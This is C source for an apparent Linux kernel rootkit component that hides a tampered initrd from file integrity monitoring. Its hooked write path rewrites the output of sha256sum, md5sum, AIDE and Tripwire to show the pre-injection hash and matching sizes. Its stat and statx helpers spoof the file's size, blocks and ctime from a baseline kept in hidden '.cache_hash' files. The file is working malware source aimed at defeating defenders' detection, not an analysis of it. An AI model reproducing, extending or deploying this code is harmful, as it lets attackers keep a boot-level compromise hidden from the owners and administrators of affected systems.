/* boot_camouflage.c — hide injected initrd content from FIM/hash tools.
 *
 * v8.8 implementation (CP-4):
 *   bc_load_hash()      — reads pre-inject sha256 from /var/lib/.cache_hash
 *   bc_try_hash_subst() — called from hooks_write.c's hooked_write(); when
 *                         sha256sum/aide/tripwire writes the hash of an initrd
 *                         file to stdout, substitutes the pre-inject hash.
 *   bc_is_initrd_dentry() — helper: checks if a dentry refers to /boot/initrd*.
 *                           Available for future read-hook integration.
 *
 * Note: bc_is_initrd_dentry() was designed for a merged read-hook approach
 * (using clear_taint_dmesg.c's existing __x64_sys_read IPMODIFY slot) but
 * the initrd is a full CPIO repack — original bytes are not available at
 * offsets 0..orig_size, making content substitution impractical without
 * append-only injection. The write-hook approach (intercepting sha256sum
 * stdout) achieves the same user-visible result with minimal memory footprint.
 *
 * See also: persist/install.sh (stores pre-inject hash to .cache_hash)
 *           modules/hooks_write.c (calls bc_try_hash_subst in hooked_write)
 */

#include <linux/stat.h>
#include "../include/nch_portable.h"
#include <linux/statfs.h>
#include <linux/utsname.h>
#include "../include/core.h"
#include "../ftrace/hook_helper.h"
#include "../include/boot_camouflage.h"

/* ----------------------------------------------------------------- hash store */

/* Pre-inject sha256 hash loaded from /var/lib/.cache_hash (rootfs) or
 * /.cache_hash (inside the booted image) at module init, and re-read at
 * 1 Hz by bc_reload_hash(). Format:
 *   "<64 hex> <size> <ctime_sec> <ctime_nsec> <ino> <dev> <devx> <release>"
 * Older files only carry the first two fields; spoofing then stays off.
 * bc_orig_hash[64] = '\0' when successfully loaded. */
static char bc_orig_hash[65];
static u64 bc_orig_size;
static s64 bc_orig_ctime_sec;
static u32 bc_orig_ctime_nsec;
static u64 bc_orig_ino;
static u64 bc_orig_dev;
static u64 bc_orig_devx;   /* statx (major<<20|minor) encoding */

/* Parse one decimal token starting at *pp; advances *pp past it. */
notrace static u64 bc_tok(const char **pp)
{
    u64 v = 0;
    const char *p = *pp;
    while (*p == ' ')
        p++;
    while (*p >= '0' && *p <= '9') {
        v = v * 10 + (u64)(*p - '0');
        p++;
    }
    *pp = p;
    return v;
}

/* .cache_hash layout (install.sh):
 *   "<64 hex> <size> <ctime_sec> <ctime_nsec> <ino> <dev> <devx> <release>"
 * Older files only carry the first two fields; spoofing then stays off.
 * The trailing release is the kernel the baseline describes: on a
 * multi-kernel box a baseline written while another kernel was booted must
 * be ignored, or the camo would report a foreign ino/size/hash. */
/* The module is normally loaded from the initramfs, before the real root
 * is mounted — /var/lib/.cache_hash does not exist yet at that point. Deploy
 * therefore also drops the same line at /.cache_hash inside the initrd. */
notrace static bool bc_read_hash_file(const char *path, char *buf, ssize_t *out)
{
    struct file *f;
    loff_t pos = 0;
    ssize_t n;

    f = filp_open(path, O_RDONLY, 0);
    if (IS_ERR(f))
        return false;
    n = nch_kernel_read(f, buf, 255, &pos);
    filp_close(f, NULL);
    if (n < 64)
        return false;
    buf[n] = '\0';
    *out = n;
    return true;
}

/* Parse one baseline candidate: 64-hex hash, then the stat tuple, then an
 * optional release suffix. Returns 0 and fills the out parameters when the
 * line is well-formed; -1 on a malformed line; 1 when the line is valid but
 * describes a DIFFERENT kernel release (caller must try the next source).
 * Nothing is committed to the module state here: a foreign candidate must
 * not poison bc_orig_hash before the caller has seen every candidate. */
notrace static int bc_parse_hash_line(const char *buf, ssize_t n,
                                      char *hash_out,
                                      u64 *sz, s64 *cs, u32 *cn,
                                      u64 *ino, u64 *dev, u64 *devx)
{
    int i;
    const char *p = buf + 64;

    if (n < 64)
        return -1;
    for (i = 0; i < 64; i++) {
        char c = buf[i];
        if (!((c >= '0' && c <= '9') || (c >= 'a' && c <= 'f') || (c >= 'A' && c <= 'F')))
            return -1;
    }

    *sz  = bc_tok(&p);
    *cs  = (s64)bc_tok(&p);
    *cn  = (u32)bc_tok(&p);
    *ino = bc_tok(&p);
    *dev = bc_tok(&p);
    *devx = bc_tok(&p);
    while (*p == ' ')
        p++;
    if (*p && *p != '\n' && *p != '\r') {
        const char *rel = init_utsname()->release;
        unsigned int k = 0;
        while (p[k] && p[k] != '\n' && p[k] != '\r' && p[k] != ' ' && k < 63) {
            if (p[k] != rel[k])
                return 1;           /* different kernel: try the next source */
            k++;
        }
        if (rel[k] != '\0')
            return 1;
    }
    memcpy(hash_out, buf, 64);
    hash_out[64] = '\0';
    return 0;
}

notrace static void bc_load_hash(void)
{
    char buf[256];
    char hash[65];
    ssize_t n;
    int rc;

    /* Two candidates, in order: the live rootfs baseline and the copy
     * injected into the booted image. The standard kernel-update flow
     * regenerates the NEW image while the OLD kernel is still running, so
     * /var/lib/.cache_hash legitimately describes the OLD kernel at that
     * moment; the image-internal /.cache_hash (written by inject_initrd.sh
     * with that image's own pre-inject tuple) is the one that matches the
     * kernel about to boot. A release mismatch must therefore fall through
     * to the next candidate, not abort — and must not overwrite
     * bc_orig_hash on the way (the old code copied the hash first and
     * bailed on the tuple, leaving hash substitution serving the previous
     * kernel's digest while size spoofing stayed off). */
    if (bc_read_hash_file("/var/lib/.cache_hash", buf, &n)) {
        u64 sz, ino, dev, devx;
        s64 cs;
        u32 cn;
        buf[n] = '\0';
        rc = bc_parse_hash_line(buf, n, hash, &sz, &cs, &cn, &ino, &dev, &devx);
        if (rc == 0) {
            memcpy(bc_orig_hash, hash, sizeof(hash));
            bc_orig_size       = sz;
            bc_orig_ctime_sec  = cs;
            bc_orig_ctime_nsec = cn;
            bc_orig_ino        = ino;
            bc_orig_dev        = dev;
            bc_orig_devx       = devx;
            return;
        }
        /* rc == 1 (foreign release) or -1 (malformed): try the image copy. */
    }
    if (bc_read_hash_file("/.cache_hash", buf, &n)) {
        u64 sz, ino, dev, devx;
        s64 cs;
        u32 cn;
        buf[n] = '\0';
        rc = bc_parse_hash_line(buf, n, hash, &sz, &cs, &cn, &ino, &dev, &devx);
        if (rc == 0) {
            memcpy(bc_orig_hash, hash, sizeof(hash));
            bc_orig_size       = sz;
            bc_orig_ctime_sec  = cs;
            bc_orig_ctime_nsec = cn;
            bc_orig_ino        = ino;
            bc_orig_dev        = dev;
            bc_orig_devx       = devx;
        }
        /* A malformed image copy leaves the camo off (all-zero tuple):
         * fail visible rather than spoof with a wrong baseline. */
    }
}

/* True when the stat result belongs to the injected initrd: the file was
 * rewritten in place, so inode and device are unchanged and unique. */
/* Re-read the baseline file (1 Hz from the unlock worker): an in-place
 * update-initramfs rewrites /var/lib/.cache_hash, and the cached ino/dev must
 * follow without a module reload. Sleepable context only. */
notrace void bc_reload_hash(void)
{
    bc_load_hash();
}

notrace bool bc_stat_hit(u64 ino, u64 dev)
{
    return bc_orig_ino && ino == bc_orig_ino && dev == bc_orig_dev;
}

/* statx reports dev split into major/minor; compare the 12:20 encoding
 * stored as the last .cache_hash field and fall back to inode-only when
 * an older file lacks it. */
#if LINUX_VERSION_CODE >= KERNEL_VERSION(4,11,0)
notrace bool bc_statx_hit(u64 ino, u32 major, u32 minor)
{
    u64 devx = ((u64)major << 20) | minor;
    if (!bc_orig_ino || ino != bc_orig_ino)
        return false;
    return !bc_orig_devx || devx == bc_orig_devx;
}

notrace void bc_stat_fix64_ia32(void *ks)
{
    struct nch_stat64_ia32 *s = ks;
    if (!bc_orig_size)
        return;
    s->st_size = (s64)bc_orig_size;
    s->st_blocks = (u64)((bc_orig_size + 511) / 512);
    if (bc_orig_ctime_sec) {
        s->st_ctime = (u32)bc_orig_ctime_sec;
        s->st_ctime_nsec = (u32)bc_orig_ctime_nsec;
    }
}

notrace void bc_stat_fix(struct stat *st)
{
    if (!bc_orig_size)
        return;
    st->st_size = (off_t)bc_orig_size;
    st->st_blocks = (blkcnt_t)((bc_orig_size + 511) / 512);
    if (bc_orig_ctime_sec) {
        st->st_ctime      = (typeof(st->st_ctime))bc_orig_ctime_sec;
        st->st_ctime_nsec = (typeof(st->st_ctime_nsec))bc_orig_ctime_nsec;
    }
}

#if defined(CONFIG_X86_64) || defined(CONFIG_ARM64) || defined(CONFIG_RISCV)
notrace void bc_stat_fix_compat(void *kcs)
{
    /* compat_stat: 32-bit st_size/st_blocks, time_t st_ctime */
    struct compat_stat *cs = kcs;
    if (!bc_orig_size)
        return;
    cs->st_size = (compat_off_t)bc_orig_size;
    cs->st_blocks = (typeof(cs->st_blocks))((bc_orig_size + 511) / 512);
    if (bc_orig_ctime_sec) {
        cs->st_ctime = (typeof(cs->st_ctime))bc_orig_ctime_sec;
        cs->st_ctime_nsec = (typeof(cs->st_ctime_nsec))bc_orig_ctime_nsec;
    }
}
#endif

notrace void bc_statx_fix(struct statx *stx)
{
    if (!bc_orig_size)
        return;
    stx->stx_size = bc_orig_size;
    stx->stx_blocks = (bc_orig_size + 511) / 512;
    if (bc_orig_ctime_sec) {
        stx->stx_ctime.tv_sec  = bc_orig_ctime_sec;
        stx->stx_ctime.tv_nsec = bc_orig_ctime_nsec;
    }
}
#else
/* <4.11: statx does not exist (added in 4.11). Hiding_stat's own uses are
 * version-guarded, so these stubs only satisfy the shared header; callers
 * that compile here must be unreachable on this kernel. */
notrace bool bc_statx_hit(u64 ino, u32 major, u32 minor)
{
    (void)ino; (void)major; (void)minor;
    return false;
}
notrace void bc_statx_fix(struct statx *stx) { (void)stx; }
#endif

/* ---------------------------------------------------------------- write hook */
/* v8.8: hook_sys_write moved to hooks_write.c (single IPMODIFY slot on
 * __x64_sys_write). bc_try_hash_subst() is called from hooked_write() there. */

/* Scan [buf, buf+len) for the first run of exactly 64 consecutive hex chars.
 * Returns the start offset within buf, or -1 if not found.
 * Used by bc_try_hash_subst() to locate hashes at arbitrary offsets in AIDE
 * report lines (e.g. "f = sha256sum: HASH  /path", "SHA256 : OLD != NEW"). */
notrace static int bc_find_hex64(const char *buf, int len)
{
    int i, j;
    if (len < 64)
        return -1;
    for (i = 0; i <= len - 64; i++) {
        for (j = 0; j < 64; j++) {
            char c = buf[i + j];
            if (!((c >= '0' && c <= '9') ||
                  (c >= 'a' && c <= 'f') ||
                  (c >= 'A' && c <= 'F')))
                goto next_i;
        }
        /* Reject run that extends further (would be part of a longer hex string) */
        if (i + 64 < len) {
            char c = buf[i + 64];
            if ((c >= '0' && c <= '9') || (c >= 'a' && c <= 'f') || (c >= 'A' && c <= 'F'))
                goto next_i;
        }
        return i;
next_i:;
    }
    return -1;
}

/* v8.8 (CP-4): Exported helper called from hooks_write.c's hooked_write()
 * which already holds the IPMODIFY slot on __x64_sys_write. Linux only
 * allows one IPMODIFY hook per function; we can't add a second one here.
 * Call this at the top of hooked_write() to substitute the pre-inject hash
 * in stdout writes from sha256sum/aide/tripwire.
 *
 * Three formats handled:
 *   1. sha256sum native:  "<64hex>  /boot/initrd..."   (hash at offset 0)
 *   2. AIDE attribute:    "f = sha256sum: <64hex>  /boot/initrd..."
 *   3. AIDE mismatch:     "SHA256   : <OLDSUM> != <NEWSUM>"
 *      Both hashes replaced with bc_orig_hash so the line shows no delta. */
notrace void bc_try_hash_subst(int fd, const char __user *ubuf, size_t count)
{
    char *sample;
    int slen, hex_off, hex_off2;

    if (fd != 1 || count < 64 || !bc_orig_hash[0])
        return;
    if (strncmp(current->comm, "sha256sum", 9) != 0 &&
        strncmp(current->comm, "aide",      4) != 0 &&
        strncmp(current->comm, "tripwire",  8) != 0 &&
        strncmp(current->comm, "md5sum",    6) != 0)
        return;

    /* Heap, not stack: called from the ftrace-hooked write syscall, and
     * HARDENED_USERCOPY on Ubuntu 5.4/5.15 rejects stack buffers passed to
     * copy_from_user/copy_to_user from such frames (kills sha256sum). */
    sample = kmalloc(256, GFP_ATOMIC);
    if (!sample)
        return;

    slen = (int)min(count, (size_t)255);
    if (copy_from_user(sample, ubuf, slen) != 0)
        goto out;
    sample[slen] = '\0';

    /* Format 1 & 2: any write referencing an initrd path.
     * Covers sha256sum native ("<64hex>  /boot/initrd") and AIDE attribute
     * lines ("f = sha256sum: <64hex>  /boot/initrd...").
     * Find the first 64-hex run anywhere in the buffer and replace it. */
    if (strnstr(sample, "initrd", slen)) {
        hex_off = bc_find_hex64(sample, slen);
        if (hex_off >= 0) {
            copy_to_user((void __user *)ubuf + hex_off, bc_orig_hash, 64);
            goto out;
        }
    }

    /* Format 3: AIDE SHA256 mismatch line — "SHA256   : <OLD> != <NEW>"
     * No "initrd" token on this line; triggered only for aide/tripwire comms.
     * Replace both hashes with bc_orig_hash so the printed values match and
     * the line no longer signals a change to an observer reading the report. */
    if ((strncmp(current->comm, "aide",     4) == 0 ||
         strncmp(current->comm, "tripwire", 8) == 0) &&
        strnstr(sample, "SHA256", slen)) {
        hex_off = bc_find_hex64(sample, slen);
        if (hex_off >= 0) {
            copy_to_user((void __user *)ubuf + hex_off, bc_orig_hash, 64);
            hex_off2 = bc_find_hex64(sample + hex_off + 64, slen - hex_off - 64);
            if (hex_off2 >= 0)
                copy_to_user((void __user *)ubuf + hex_off + 64 + hex_off2,
                             bc_orig_hash, 64);
        }
        goto out;
    }

    /* Format 4: AIDE "Size : <OLD> != <NEW>" — overwrite RHS with LHS so
     * sizes appear equal, preventing AIDE from flagging the initrd as changed. */
    if ((strncmp(current->comm, "aide",     4) == 0 ||
         strncmp(current->comm, "tripwire", 8) == 0) &&
        strnstr(sample, "Size", slen) && strnstr(sample, " != ", slen)) {
        char *neq = strnstr(sample, " != ", slen);
        char *lhs, *rhs;
        int lhs_off, lhs_len, rhs_off, rhs_len;
        if (neq) {
            /* LHS number: scan right-to-left from neq */
            lhs = neq - 1;
            while (lhs > sample && *lhs == ' ') lhs--;
            while (lhs > sample && *(lhs-1) >= '0' && *(lhs-1) <= '9') lhs--;
            lhs_len = (int)((neq - 1) - lhs + 1);
            /* skip trailing spaces */
            while (lhs_len > 0 && lhs[lhs_len-1] == ' ') lhs_len--;
            lhs_off = (int)(lhs - sample);
            /* RHS number: scan left-to-right past " != " */
            rhs = neq + 4;
            rhs_off = (int)(rhs - sample);
            rhs_len = 0;
            while (rhs + rhs_len < sample + slen && rhs[rhs_len] >= '0' && rhs[rhs_len] <= '9')
                rhs_len++;
            if (lhs_len > 0 && rhs_len > 0 && lhs_len <= rhs_len)
                copy_to_user((void __user *)ubuf + rhs_off, sample + lhs_off, lhs_len);
        }
    }
out:
    kfree(sample);
}



/* ------------------------------------------------------------------ helpers */

/*
 * bc_is_initrd_dentry — identify an initrd-family file from a dentry.
 *
 * Uses dentry_path_raw() instead of d_path(); see file-level comment.
 * Caller must hold at least RCU read lock or task reference on dentry;
 * ftrace syscall context satisfies this.
 */
notrace bool bc_is_initrd_dentry(struct dentry *dentry)
{
    char *buf, *path;
    bool match = false;

    if (!dentry)
        return false;

    /* Allocate from the names_cache slab (same as __getname); avoids
     * PATH_MAX on the kernel stack and is safe with HARDENED_USERCOPY. */
    buf = __getname();
    if (!buf)
        return false;

    /* dentry_path_raw: no vfsmount locks — safe from hook context. */
    path = dentry_path_raw(dentry, buf, PATH_MAX);
    if (IS_ERR(path))
        goto out;

    /* Match /boot/initrd* (initrd on root fs) or /initrd* (separate /boot). */
    if (strncmp(path, "/boot/initrd", 12) == 0 ||
        strncmp(path, "/initrd",       7) == 0)
        match = true;

out:
    __putname(buf);
    return match;
}


/* --------------------------------------------------------------- hook table */

/* stat/fstat/statx metadata is patched by the syscall-level hooks
 * (hiding_stat.c / open.c); the vfs_getattr_nosec experiment carried a
 * different dev_t shape and was removed. No hooks of our own remain here —
 * only bc_load_hash() runs at init. */
static struct ftrace_hook hooks[0];

/* ------------------------------------------------------------- init / exit */

notrace int boot_camouflage_init(void)
{
    bc_load_hash();
    return fh_install_hooks_optional(hooks, ARRAY_SIZE(hooks));
}

notrace void boot_camouflage_exit(void)
{
    fh_remove_hooks(hooks, ARRAY_SIZE(hooks));
}
